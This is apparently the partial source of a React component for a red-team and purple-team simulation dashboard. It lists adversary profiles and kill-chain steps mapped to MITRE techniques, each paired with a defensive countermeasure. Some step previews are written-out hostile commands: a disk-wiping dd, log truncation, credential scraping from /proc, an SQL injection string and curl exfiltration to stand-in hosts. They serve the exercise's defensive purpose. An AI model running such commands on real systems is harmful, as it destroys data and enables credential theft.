import React, { useEffect, useMemo, useRef, useState } from 'react';
import * as d3 from 'd3';
import {
  Crosshair,
  Play,
  RotateCcw,
  ShieldAlert,
  ShieldCheck,
  AlertTriangle,
  CheckCircle2,
  XCircle,
  Activity,
  Server,
  Plus,
  Clock,
  Terminal,
  ArrowRight,
  Lock,
  Layers,
  Eye,
  Radio,
  Globe,
  Download,
} from 'lucide-react';
import {
  collection,
  doc,
  limit,
  onSnapshot,
  query,
  serverTimestamp,
  setDoc,
  where,
} from 'firebase/firestore';
import {
  db,
  OperationType,
  handleFirestoreError,
  sanitizeFirestoreId,
  truncateString,
} from '../firebase';
import { useFirebase } from '../context/FirebaseContext';
import { FirewallNode, EdrSensor } from '../types/security';
import {
  executeGraphQL,
  RED_TEAM_STATE_QUERY,
  LAUNCH_RED_TEAM_MUTATION,
  REGISTER_RELATIONAL_ASSET_MUTATION,
  RedTeamExerciseGql,
  RelationalAssetGql,
} from '../lib/graphqlClient';
import {
  RedTeamExecutionLogPanel,
  RedTeamExecutionLogEntry,
  resolveMitreTacticId,
} from './RedTeamExecutionLogPanel';
import { RedTeamAttackGlobe3D } from './RedTeamAttackGlobe3D';
import {
  RedTeamScenarioBuilder,
  CustomEmulationScenarioPayload,
  SovereignEnclaveId,
} from './RedTeamScenarioBuilder';
import { RedTeamCampaignDashboard } from './RedTeamCampaignDashboard';
import { MitreNistEbiosCoverageMatrix } from './MitreNistEbiosCoverageMatrix';
import { TriTeamAdversarialGraphicsStudio } from './TriTeamAdversarialGraphicsStudio';
import { useTriTeamThreatSync } from '../utils/triTeamThreatSync';

interface RedTeamOperationsCenterProps {
  firewalls: FirewallNode[];
  edrSensors: EdrSensor[];
  onInjectScenario: (scenarioId: string) => void;
  onNavigateTab: (tab: any) => void;
}

type ExecutionMode = 'PURPLE_TEAM_VALIDATE' | 'BLIND_RED_TEAM' | 'DORA_TLPT_AUDIT';
type StepVerdict = 'PENDING' | 'RUNNING' | 'BLOCKED' | 'DETECTED' | 'BYPASSED';

interface KillChainStepDef {
  id: string;
  order: number;
  tactic: string;
  techniqueId: string;
  techniqueName: string;
  commandPreview: string;
  defenseLayer: 'Perimeter PF/eBPF' | 'NSX-T DFW/ATP' | 'EDR Kernel LSM' | 'ZTNA / IAM';
  baseBlockProbability: number;
  baseDetectionSeconds: number;
  blueTeamCountermeasure: string;
  targetEnclave?: SovereignEnclaveId;
  flowSpeedMbps?: number;
}

interface AdversaryProfile {
  id: string;
  codeName: string;
  actorGroup: string;
  originMotivation: string;
  targetScope: string;
  doraTlptCategory: string;
  socScenarioId: string;
  mitreSummary: string;
  steps: KillChainStepDef[];
}

interface StepExecutionResult extends KillChainStepDef {
  verdict: StepVerdict;
  observedMttdSec: number | null;
  telemetryNote: string;
}

interface FirestoreRedTeamOp {
  id: string;
  operationId: string;
  operationName: string;
  adversaryProfile: string;
  executionMode: ExecutionMode;
  targetScope: string;
  detectionRatePct: number;
  mttdSeconds: number;
  blockedSteps: number;
  totalSteps: number;
  mitreTactics: string;
  status: 'COMPLETED' | 'REMEDIATION_REQUIRED';
}

interface MatrixCellDatum {
  tactic: string;
  layer: string;
  coveragePct: number;
  blockedCount: number;
  bypassedCount: number;
  sampleTechnique: string;
  gapNote: string;
}

const ADVERSARY_PROFILES: AdversaryProfile[] = [
  {
    id: 'apt29-midnight',
    codeName: 'OP-MIDNIGHT-SOVEREIGN',
    actorGroup: 'APT29 / Midnight Blizzard',
    originMotivation: 'State-aligned identity & OAuth token harvesting',
    targetScope: 'EU Sovereign ZTNA Enclave & SDDC Tier-0',
    doraTlptCategory: 'DORA Art. 26 TLPT — Core Identity & Clearing',
    socScenarioId: 'scenario-c2-lateral',
    mitreSummary: 'TA0001 Initial Access, TA0006 Credential Access, TA0008 Lateral Movement, TA0011 C2',
    steps: [
      {
        id: 'm1',
        order: 1,
        tactic: 'Initial Access',
        techniqueId: 'T1190',
        techniqueName: 'Edge Gateway OIDC Token Spray',
        commandPreview: 'POST /oauth2/token grant_type=password_spray_burst',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.88,
        baseDetectionSeconds: 9,
        blueTeamCountermeasure: 'Enforce OpenBSD PF <bruteforce> adaptive rate-limit + FIDO2 WebAuthn.',
      },
      {
        id: 'm2',
        order: 2,
        tactic: 'Execution',
        techniqueId: 'T1059.004',
        techniqueName: 'In-Memory Python / eBPF Loader',
        commandPreview: 'memfd_create("kworker_sync") -> execveat(AT_EMPTY_PATH)',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.82,
        baseDetectionSeconds: 14,
        blueTeamCountermeasure: 'Lock down Linux IMA/LSM fileless memfd execution policy on jump hosts.',
      },
      {
        id: 'm3',
        order: 3,
        tactic: 'Credential Access',
        techniqueId: 'T1528',
        techniqueName: 'Short-Lived Service Account Token Theft',
        commandPreview: 'curl -H "Metadata-Flavor: Internal" /v1/identity/token',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.72,
        baseDetectionSeconds: 26,
        blueTeamCountermeasure: 'Bind service tokens to hardware TPM2 mTLS client certificates (PoP).',
      },
      {
        id: 'm4',
        order: 4,
        tactic: 'Lateral Movement',
        techniqueId: 'T1021.004',
        techniqueName: 'East-West SSH Pivot Across SDDC Leaf',
        commandPreview: 'ssh -J jump-eu-01 10.240.14.20 -o ProxyCommand=nc',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.86,
        baseDetectionSeconds: 12,
        blueTeamCountermeasure: 'Apply NSX-T DFW tag-based micro-segmentation deny between app & vault.',
      },
      {
        id: 'm5',
        order: 5,
        tactic: 'Command & Control',
        techniqueId: 'T1071.001',
        techniqueName: 'Low-Jitter TLS 1.3 Domain Fronting',
        commandPreview: 'HTTPS/2 multiplexed beacon -> cdn-edge-eu[.]invalid',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.68,
        baseDetectionSeconds: 31,
        blueTeamCountermeasure: 'Enable JA4+ TLS fingerprint drift alerts and strict egress SNI allowlists.',
      },
      {
        id: 'm6',
        order: 6,
        tactic: 'Exfiltration',
        techniqueId: 'T1567.002',
        techniqueName: 'Staged Archive Transfer to Cloud Object Store',
        commandPreview: 'rclone copy /var/backups/ledger.enc remote:eu-drop',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.79,
        baseDetectionSeconds: 19,
        blueTeamCountermeasure: 'Block unapproved egress destinations in NSX-T Tier-0 and enforce DLP.',
      },
    ],
  },
  {
    id: 'volt-typhoon-ot',
    codeName: 'OP-PURDUE-DIODE-BREACH',
    actorGroup: 'Volt Typhoon (OT/ICS Pre-Positioning)',
    originMotivation: 'Living-off-the-land critical infrastructure persistence',
    targetScope: 'Purdue L2 OT/SCADA Diode & Edge Routers',
    doraTlptCategory: 'NIS2 & IEC 62443 Critical Infrastructure Exercise',
    socScenarioId: 'scenario-dns-tunnel',
    mitreSummary: 'TA0001 Initial Access, TA0005 Defense Evasion, TA0008 Lateral Movement, TA0040 Impact',
    steps: [
      {
        id: 'v1',
        order: 1,
        tactic: 'Initial Access',
        techniqueId: 'T1133',
        techniqueName: 'SOHO / Edge Appliance VPN Session Hijack',
        commandPreview: 'POST /dana-na/auth/url_admin/welcome.cgi',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.85,
        baseDetectionSeconds: 11,
        blueTeamCountermeasure: 'Eliminate legacy SSL-VPN; enforce WireGuard + ML-KEM-768 PQC enclave.',
      },
      {
        id: 'v2',
        order: 2,
        tactic: 'Defense Evasion',
        techniqueId: 'T1070.002',
        techniqueName: 'Syslog Ring-Buffer Truncation Attempt',
        commandPreview: 'truncate -s 0 /var/log/auth.log && unset HISTFILE',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.91,
        baseDetectionSeconds: 7,
        blueTeamCountermeasure: 'Stream append-only auditd logs to immutable PostgreSQL forensic ledger.',
      },
      {
        id: 'v3',
        order: 3,
        tactic: 'Discovery',
        techniqueId: 'T1046',
        techniqueName: 'Passive ARP & Modbus TCP Port Sweep',
        commandPreview: 'nmap -sT -p 502,2404,4840 10.99.20.0/24',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.89,
        baseDetectionSeconds: 8,
        blueTeamCountermeasure: 'NSX Advanced ATP IDS flags unexpected Modbus/IEC-104 discovery packets.',
      },
      {
        id: 'v4',
        order: 4,
        tactic: 'Lateral Movement',
        techniqueId: 'T1090.001',
        techniqueName: 'Living-off-the-Land Portproxy Tunnel to OT DMZ',
        commandPreview: 'socat TCP-LISTEN:8443,fork TCP:10.99.20.14:502',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.74,
        baseDetectionSeconds: 22,
        blueTeamCountermeasure: 'Enforce hardware optical data-diode unidirectional IT->OT policy.',
      },
      {
        id: 'v5',
        order: 5,
        tactic: 'Command & Control',
        techniqueId: 'T1071.004',
        techniqueName: 'High-Entropy TXT Record DNS Tunneling',
        commandPreview: 'dig +short 9f8a12e4b0.c2-ot[.]example TXT',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.83,
        baseDetectionSeconds: 15,
        blueTeamCountermeasure: 'Enforce Unbound RPZ + Shannon entropy DNS filter at XDP perimeter.',
      },
      {
        id: 'v6',
        order: 6,
        tactic: 'Exfiltration',
        techniqueId: 'T0802',
        techniqueName: 'OPC-UA Historian Configuration Harvest',
        commandPreview: 'opcua-cli read ns=2;s=Substation.BreakerMap',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.69,
        baseDetectionSeconds: 28,
        blueTeamCountermeasure: 'Require four-eyes JIT PAM approval for OT historian read sessions.',
      },
    ],
  },
  {
    id: 'ransomhub-worm',
    codeName: 'OP-SHADOW-ENCRYPT-WORM',
    actorGroup: 'RansomHub Double-Extortion Syndicate',
    originMotivation: 'Rapid hypervisor encryption & backup sabotage',
    targetScope: 'Core PostgreSQL Vault & ESXi / KVM Cluster',
    doraTlptCategory: 'DORA Art. 25 Operational Resilience Stress Test',
    socScenarioId: 'scenario-ransomware',
    mitreSummary: 'TA0002 Execution, TA0006 Credential Access, TA0008 Lateral Movement, TA0040 Impact',
    steps: [
      {
        id: 'r1',
        order: 1,
        tactic: 'Initial Access',
        techniqueId: 'T1195.002',
        techniqueName: 'Trojanized CI/CD Artifact Package Execution',
        commandPreview: 'npm run postinstall -> ./stage0_dropper --silent',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.78,
        baseDetectionSeconds: 16,
        blueTeamCountermeasure: 'Verify CycloneDX/SPDX SBOM signatures before build container promotion.',
      },
      {
        id: 'r2',
        order: 2,
        tactic: 'Credential Access',
        techniqueId: 'T1003.008',
        techniqueName: 'PAM / Shadow & SSH Agent Socket Scraping',
        commandPreview: 'cat /proc/*/environ | grep SSH_AUTH_SOCK',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.92,
        baseDetectionSeconds: 6,
        blueTeamCountermeasure: 'Kernel YARA + ptrace/procfs scope hardening (yama.ptrace_scope=2).',
      },
      {
        id: 'r3',
        order: 3,
        tactic: 'Lateral Movement',
        techniqueId: 'T1570',
        techniqueName: 'SMB/NFS Lateral Payload Staging Across Nodes',
        commandPreview: 'rsync -az ./enc_elf 10.240.30.12:/tmp/.systemd',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.87,
        baseDetectionSeconds: 10,
        blueTeamCountermeasure: 'NSX-T Distributed Firewall quarantines east-west SMB/rsync bursts.',
      },
      {
        id: 'r4',
        order: 4,
        tactic: 'Defense Evasion',
        techniqueId: 'T1490',
        techniqueName: 'Snapshot & WAL Archive Deletion Attempt',
        commandPreview: 'pg_archivecleanup /var/lib/postgresql/wal_archive',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.84,
        baseDetectionSeconds: 13,
        blueTeamCountermeasure: 'Enforce WORM Object-Lock immutable PITR backups with separate KMS keys.',
      },
      {
        id: 'r5',
        order: 5,
        tactic: 'Execution',
        techniqueId: 'T1486',
        techniqueName: 'High-Velocity ChaCha20 Volume Encryption Burst',
        commandPreview: './enc_elf --threads=16 --ext=.locked /srv/data',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.94,
        baseDetectionSeconds: 4,
        blueTeamCountermeasure: 'Autonomous SOAR kills process tree and freezes host NIC via eBPF.',
      },
      {
        id: 'r6',
        order: 6,
        tactic: 'Exfiltration',
        techniqueId: 'T1048.003',
        techniqueName: 'UDP / WireGuard Rogue Egress Exfiltration',
        commandPreview: 'wg-quick up /tmp/rogue_exfil.conf',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.81,
        baseDetectionSeconds: 18,
        blueTeamCountermeasure: 'Strict egress UDP/51820 allowlist restricted to signed enclave peers.',
      },
    ],
  },
  {
    id: 'fin7-graphql-api',
    codeName: 'OP-GRAPHQL-CLEARING-ABUSE',
    actorGroup: 'FIN7 Financial API Intrusion Cell',
    originMotivation: 'API batching abuse, WAF bypass & clearing ledger theft',
    targetScope: 'NSX Advanced ALB WAF & GraphQL Telemetry Plane',
    doraTlptCategory: 'DORA Art. 26 TLPT — Payment & API Gateway',
    socScenarioId: 'scenario-syn-flood',
    mitreSummary: 'TA0001 Initial Access, TA0009 Collection, TA0010 Exfiltration, TA0040 Impact',
    steps: [
      {
        id: 'f1',
        order: 1,
        tactic: 'Initial Access',
        techniqueId: 'T1190',
        techniqueName: 'GraphQL Deeply Nested Introspection Flood',
        commandPreview: 'POST /api/graphql { __schema { types { fields ... } } }',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.89,
        baseDetectionSeconds: 9,
        blueTeamCountermeasure: 'Enforce NSX Advanced ALB WAF query-depth limits & strict SDL allowlist.',
      },
      {
        id: 'f2',
        order: 2,
        tactic: 'Credential Access',
        techniqueId: 'T1550.001',
        techniqueName: 'Replayed Expired JWT Bearer Token Injection',
        commandPreview: 'Authorization: Bearer eyJhbGciOiJSUzI1NiJ9.expired...',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.96,
        baseDetectionSeconds: 3,
        blueTeamCountermeasure: 'Server-side Firebase Admin ID token verification rejects forged/expired JWTs.',
      },
      {
        id: 'f3',
        order: 3,
        tactic: 'Defense Evasion',
        techniqueId: 'T1001',
        techniqueName: 'HTTP/2 Rapid Reset + SYN Burst Diversion',
        commandPreview: 'h2-rapid-reset --streams 50000 --target edge-fw-01',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.87,
        baseDetectionSeconds: 8,
        blueTeamCountermeasure: 'eBPF/XDP SYN-cookie + HTTP/2 RST_STREAM threshold drop at wire speed.',
      },
      {
        id: 'f4',
        order: 4,
        tactic: 'Lateral Movement',
        techniqueId: 'T1021',
        techniqueName: 'BOLA / Cross-Tenant Asset ID Enumeration',
        commandPreview: 'query { relationalAssets(tier: "CORE_DATA_VAULT") }',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.93,
        baseDetectionSeconds: 5,
        blueTeamCountermeasure: 'PostgreSQL owner_id row scoping + Firestore rules ownerId enforcement.',
      },
      {
        id: 'f5',
        order: 5,
        tactic: 'Execution',
        techniqueId: 'T1190',
        techniqueName: 'Parameterized SQL Injection Probe on Filter Args',
        commandPreview: 'variables: { tier: "\' OR 1=1; DROP TABLE --" }',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.98,
        baseDetectionSeconds: 2,
        blueTeamCountermeasure: 'Drizzle ORM parameterized queries + strict enum allowlisting neutralize SQLi.',
      },
      {
        id: 'f6',
        order: 6,
        tactic: 'Exfiltration',
        techniqueId: 'T1020',
        techniqueName: 'Automated Paginated Bulk Scraping Attempt',
        commandPreview: 'for page in 1..500: POST /api/graphql forensicLogs(limit:5000)',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.76,
        baseDetectionSeconds: 21,
        blueTeamCountermeasure: 'Cap query limits (<=100) and apply sliding-window token bucket rate limits.',
      },
    ],
  },
  {
    id: 'sandworm-grid-wiper',
    codeName: 'OP-GRID-BLACKOUT-2026',
    actorGroup: 'Sandworm / APT44 (Destructive Grid & Wiper Unit)',
    originMotivation: 'Geopolitical wartime energy-grid disruption & destructive disk wiper',
    targetScope: 'EU Substation IEC 60870-5-104 SCADA & Regional BGP Peering',
    doraTlptCategory: 'NIS2 Art. 21 & French LPM OIV Energy Grid Crisis Exercise',
    socScenarioId: 'scenario-ransomware',
    mitreSummary: 'TA0001 Initial Access, TA0005 Defense Evasion, TA0008 Lateral Movement, TA0040 Destructive Impact',
    steps: [
      {
        id: 'sw1',
        order: 1,
        tactic: 'Initial Access',
        techniqueId: 'T1190',
        techniqueName: 'Edge Perimeter Router & BGP Peering Hijack Probe',
        commandPreview: 'bgpsim announce --prefix 198.51.100.0/24 --origin-spoof AS44812',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.91,
        baseDetectionSeconds: 6,
        blueTeamCountermeasure: 'Enforce RPKI ROV Invalid Drop + OpenBSD bgpd strict prefix filters.',
      },
      {
        id: 'sw2',
        order: 2,
        tactic: 'Credential Access',
        techniqueId: 'T1003.003',
        techniqueName: 'Domain Controller AD / Kerberos Golden Ticket Forgery',
        commandPreview: 'rubeus golden /rc4:krbtgt_hash /domain:grid.sovereign.eu',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.84,
        baseDetectionSeconds: 14,
        blueTeamCountermeasure: 'Eliminate standing Tier-0 domain admins; enforce FIDO2 AAL3 + JIT PAM.',
      },
      {
        id: 'sw3',
        order: 3,
        tactic: 'Lateral Movement',
        techniqueId: 'T1021.002',
        techniqueName: 'GPO-Orchestrated OT Jump-Host Pivot Across DMZ',
        commandPreview: 'gpupdate /force -> deploy caddy_wiper_stage2.exe to OT-HMI',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.88,
        baseDetectionSeconds: 9,
        blueTeamCountermeasure: 'Hardware optical data-diode & NSX-T DFW default-deny IT-to-OT GPO paths.',
      },
      {
        id: 'sw4',
        order: 4,
        tactic: 'Defense Evasion',
        techniqueId: 'T1562.001',
        techniqueName: 'Signed Vulnerable Kernel Driver (BYOVD) EDR Tamper',
        commandPreview: 'sc create kd_bypass binPath=C:\\Temp\\vuln_drv.sys type=kernel',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.89,
        baseDetectionSeconds: 7,
        blueTeamCountermeasure: 'HarfangLab / Linux IMA kernel driver blocklist & TPM measured boot.',
      },
      {
        id: 'sw5',
        order: 5,
        tactic: 'Execution',
        techniqueId: 'T0855',
        techniqueName: 'Unauthorized IEC 60870-5-104 Substation Breaker Trip',
        commandPreview: 'iec104-cmd --asdu 45 --ioa 1024 --state OPEN --target 10.99.4.12',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.77,
        baseDetectionSeconds: 18,
        blueTeamCountermeasure: 'Nozomi Guardian OT DPI flags anomalous IEC-104 ASDU commands & isolates PLC.',
      },
      {
        id: 'sw6',
        order: 6,
        tactic: 'Exfiltration',
        techniqueId: 'T1485',
        techniqueName: 'MBR / Partition Table Destructive Wiper Finalization',
        commandPreview: 'dd if=/dev/zero of=/dev/nvme0n1 bs=1M count=64 conv=notrunc',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.93,
        baseDetectionSeconds: 4,
        blueTeamCountermeasure: 'Kernel LSM raw-block-device write block + immutable WORM air-gapped recovery.',
      },
    ],
  },
  {
    id: 'lazarus-swift-treasury',
    codeName: 'OP-SWIFT-TREASURY-HEIST',
    actorGroup: 'Lazarus / Diamond Sleet (Financial State Intrusion)',
    originMotivation: 'Sanctions-evasion liquidity theft & clearing HSM compromise',
    targetScope: 'SWIFT Alliance / SEPA Instant Settlement & CI/CD Pipeline',
    doraTlptCategory: 'DORA Art. 26 TLPT — Tier-1 Financial Clearing & Treasury',
    socScenarioId: 'scenario-c2-lateral',
    mitreSummary: 'TA0001 Initial Access, TA0002 Execution, TA0006 Credential Access, TA0010 Exfiltration',
    steps: [
      {
        id: 'lz1',
        order: 1,
        tactic: 'Initial Access',
        techniqueId: 'T1195.001',
        techniqueName: 'Compromised Open-Source Dependency in Treasury CI/CD',
        commandPreview: 'git pull origin deps/iso20022-validator -> malicious postbuild',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.85,
        baseDetectionSeconds: 11,
        blueTeamCountermeasure: 'Enforce CycloneDX SBOM attestation & pinned reproducible build hashes.',
      },
      {
        id: 'lz2',
        order: 2,
        tactic: 'Execution',
        techniqueId: 'T1055.012',
        techniqueName: 'Process Hollowing Inside Signed Java Clearing Daemon',
        commandPreview: 'ptrace(PTRACE_POKETEXT) -> swift_alliance_connector_pid',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.9,
        baseDetectionSeconds: 8,
        blueTeamCountermeasure: 'eBPF LSM ptrace containment + strict seccomp-bpf memory execution guard.',
      },
      {
        id: 'lz3',
        order: 3,
        tactic: 'Credential Access',
        techniqueId: 'T1552.004',
        techniqueName: 'PKCS#11 HSM Signing Token & Vault Lease Harvest',
        commandPreview: 'pkcs11-tool --module libCryptoki2.so --sign --pin-harvest',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.88,
        baseDetectionSeconds: 10,
        blueTeamCountermeasure: 'Open-Source HSM (Nitrokey NetHSM / CrypTech) 2-of-3 M-of-N physical quorum blocks headless signing.',
      },
      {
        id: 'lz4',
        order: 4,
        tactic: 'Defense Evasion',
        techniqueId: 'T1036.005',
        techniqueName: 'Masqueraded ISO 20022 pacs.008 Reconciliation Message',
        commandPreview: 'POST /sepa/inst/pacs008 amount=48500000 currency=EUR',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.82,
        baseDetectionSeconds: 15,
        blueTeamCountermeasure: 'L7 DPI schema integrity check + out-of-band four-eyes treasury sign-off.',
      },
      {
        id: 'lz5',
        order: 5,
        tactic: 'Lateral Movement',
        techniqueId: 'T1021.004',
        techniqueName: 'Cross-Enclave Bastion Pivot via Stolen SSH Agent',
        commandPreview: 'ssh -A treasury-ops@10.240.88.10 "curl hsm-proxy:5696"',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.92,
        baseDetectionSeconds: 6,
        blueTeamCountermeasure: 'Disable SSH agent forwarding; enforce 15m JIT PAM certs bound to FIDO2.',
      },
      {
        id: 'lz6',
        order: 6,
        tactic: 'Exfiltration',
        techniqueId: 'T1041',
        techniqueName: 'Encrypted Steganographic Telemetry Egress Over HTTPS',
        commandPreview: 'curl -X POST https://cdn-relay-apac[.]invalid/metrics.png',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.79,
        baseDetectionSeconds: 19,
        blueTeamCountermeasure: 'Strict egress SNI/ASN allowlisting at OpenBSD PF & Darktrace anomaly drop.',
      },
    ],
  },
  {
    id: 'muddywater-subsea-satcom',
    codeName: 'OP-SUBSEA-SATCOM-DISRUPTION',
    actorGroup: 'MuddyWater / CyberAv3ngers (Maritime & Telecom Hybrid Unit)',
    originMotivation: 'Subsea fiber landing station, port PLC & GNSS/Satcom hybrid disruption',
    targetScope: 'Coastal Cable Landing Station, Maritime ECDIS & LEO Satcom Edge',
    doraTlptCategory: 'LPM OIV Telecom / Maritime & IACS UR E26 Hybrid Stress Test',
    socScenarioId: 'scenario-dns-tunnel',
    mitreSummary: 'TA0001 Initial Access, TA0003 Persistence, TA0008 Lateral Movement, TA0040 Telecom Impact',
    steps: [
      {
        id: 'mw1',
        order: 1,
        tactic: 'Initial Access',
        techniqueId: 'T1190',
        techniqueName: 'Exposed Industrial Edge PLC / Satcom Modem Zero-Day',
        commandPreview: 'POST /cgi-bin/satcom_mgmt.cgi cmd=reverse_tls_shell',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.87,
        baseDetectionSeconds: 9,
        blueTeamCountermeasure: 'Zero-Trust outbound-only WireGuard ML-KEM-768 tunnel; zero exposed MGMT.',
      },
      {
        id: 'mw2',
        order: 2,
        tactic: 'Execution',
        techniqueId: 'T1219',
        techniqueName: 'Legitimate RMM Tool Abuse on Maritime Port Terminal',
        commandPreview: 'rmm-agent.exe --connect relay-me-09[.]invalid --silent',
        defenseLayer: 'EDR Kernel LSM',
        baseBlockProbability: 0.83,
        baseDetectionSeconds: 13,
        blueTeamCountermeasure: 'Application allowlisting blocks unauthorized RMM binaries on OIV nodes.',
      },
      {
        id: 'mw3',
        order: 3,
        tactic: 'Credential Access',
        techniqueId: 'T1110.003',
        techniqueName: 'Multi-Carrier RADIUS / TACACS+ Network Gear Password Spray',
        commandPreview: 'hydra -L ops_users.txt -P seasonal.txt 10.88.0.1 tacacs',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.94,
        baseDetectionSeconds: 5,
        blueTeamCountermeasure: 'Replace legacy TACACS passwords with short-lived mTLS + FIDO2 PAM.',
      },
      {
        id: 'mw4',
        order: 4,
        tactic: 'Defense Evasion',
        techniqueId: 'T1071.004',
        techniqueName: 'Covert DNS-over-HTTPS C2 Through Satcom Backhaul',
        commandPreview: 'doh-client --resolver 198.18.44.9 --beacon-jitter 45s',
        defenseLayer: 'Perimeter PF/eBPF',
        baseBlockProbability: 0.81,
        baseDetectionSeconds: 16,
        blueTeamCountermeasure: 'Force all DNS through sovereign Unbound RPZ; block rogue DoH ASNs.',
      },
      {
        id: 'mw5',
        order: 5,
        tactic: 'Lateral Movement',
        techniqueId: 'T0886',
        techniqueName: 'DWDM Optical Amplifier & Cable Station SNMPv2 Write Pivot',
        commandPreview: 'snmpset -v2c -c private 10.88.12.4 .1.3.6.1.4.1.opticalTxPower i 0',
        defenseLayer: 'NSX-T DFW/ATP',
        baseBlockProbability: 0.9,
        baseDetectionSeconds: 8,
        blueTeamCountermeasure: 'Ban SNMPv1/v2c; enforce SNMPv3 AuthPriv + out-of-band optical VLAN isolation.',
      },
      {
        id: 'mw6',
        order: 6,
        tactic: 'Exfiltration',
        techniqueId: 'T0814',
        techniqueName: 'GNSS Spoofing & Optical Routing Table Exfiltration',
        commandPreview: 'gnss-sim --spoof-offset 14nm && curl -T bgp_routes.json drop[.]invalid',
        defenseLayer: 'ZTNA / IAM',
        baseBlockProbability: 0.78,
        baseDetectionSeconds: 20,
        blueTeamCountermeasure: 'IMU cross-check alert + ETSI QKD 014 optical link loss containment.',
      },
    ],
  },
];

interface GeopoliticalTheaterDef {
  id: string;
  theater: string;
  escalationLevel: 'CRITICAL' | 'ELEVATED' | 'HIGH';
  profileId: string;
  actorSummary: string;
  criticalSectors: string;
  mandate: string;
  briefingNote: string;
}

const GEOPOLITICAL_THEATERS: GeopoliticalTheaterDef[] = [
  {
    id: 'geo-eeu-grid',
    theater: 'Eastern Europe · Energy & Grid Warfare',
    escalationLevel: 'CRITICAL',
    profileId: 'sandworm-grid-wiper',
    actorSummary: 'Sandworm / APT44',
    criticalSectors: 'Power Substations · IEC-104 SCADA · Regional IXPs',
    mandate: 'NIS2 Art. 21 · LPM OIV Energy',
    briefingNote: 'Wartime wiper + substation breaker manipulation & BGP peering hijacks targeting European grid resilience.',
  },
  {
    id: 'geo-indopac-ot',
    theater: 'Indo-Pacific · Pre-Positioned OT & Telecom',
    escalationLevel: 'CRITICAL',
    profileId: 'volt-typhoon-ot',
    actorSummary: 'Volt Typhoon',
    criticalSectors: 'Edge Routers · Purdue L2 SCADA · Water & Transport',
    mandate: 'IEC 62443 · NIS2 Critical Infra',
    briefingNote: 'Stealthy living-off-the-land edge router persistence staged for strategic crisis activation.',
  },
  {
    id: 'geo-me-maritime',
    theater: 'Middle East & Med · Subsea & Maritime',
    escalationLevel: 'HIGH',
    profileId: 'muddywater-subsea-satcom',
    actorSummary: 'MuddyWater / CyberAv3ngers',
    criticalSectors: 'Subsea Fiber Landing · Port PLCs · LEO Satcom / GNSS',
    mandate: 'LPM OIV Telecom · IACS UR E26',
    briefingNote: 'Hybrid attacks combining industrial PLC compromise, RMM abuse, and maritime GNSS/Satcom disruption.',
  },
  {
    id: 'geo-transatlantic-fin',
    theater: 'Global Financial · SWIFT & Treasury',
    escalationLevel: 'HIGH',
    profileId: 'lazarus-swift-treasury',
    actorSummary: 'Lazarus / Diamond Sleet',
    criticalSectors: 'SWIFT / SEPA Clearing · HSM Signing · CI/CD Supply Chain',
    mandate: 'DORA Art. 26 TLPT · PCI-DSS v4.0.1',
    briefingNote: 'State-directed financial supply-chain intrusion targeting treasury clearing and PKCS#11 signing quorums.',
  },
  {
    id: 'geo-eu-sovereign-id',
    theater: 'EU Sovereign Cloud · Identity & Espionage',
    escalationLevel: 'ELEVATED',
    profileId: 'apt29-midnight',
    actorSummary: 'APT29 / Midnight Blizzard',
    criticalSectors: 'OIDC / Identity Planes · Sovereign Cloud · Diplomatic',
    mandate: 'DORA Art. 9 · SecNumCloud 3.2',
    briefingNote: 'Persistent OAuth/OIDC token harvesting and low-jitter TLS 1.3 domain-fronting espionage.',
  },
];

const MATRIX_TACTICS = [
  'Initial Access',
  'Execution',
  'Credential Access',
  'Defense Evasion',
  'Lateral Movement',
  'Exfiltration',
] as const;

const MATRIX_LAYERS = [
  'Perimeter PF/eBPF',
  'NSX-T DFW/ATP',
  'EDR Kernel LSM',
  'ZTNA / IAM',
] as const;

export const RedTeamOperationsCenter: React.FC<RedTeamOperationsCenterProps> = ({
  firewalls,
  edrSensors,
  onInjectScenario,
  onNavigateTab,
}) => {
  const { user, authReady, signInWithGoogle } = useFirebase();

  const [selectedProfileId, setSelectedProfileId] = useState<string>(ADVERSARY_PROFILES[0].id);
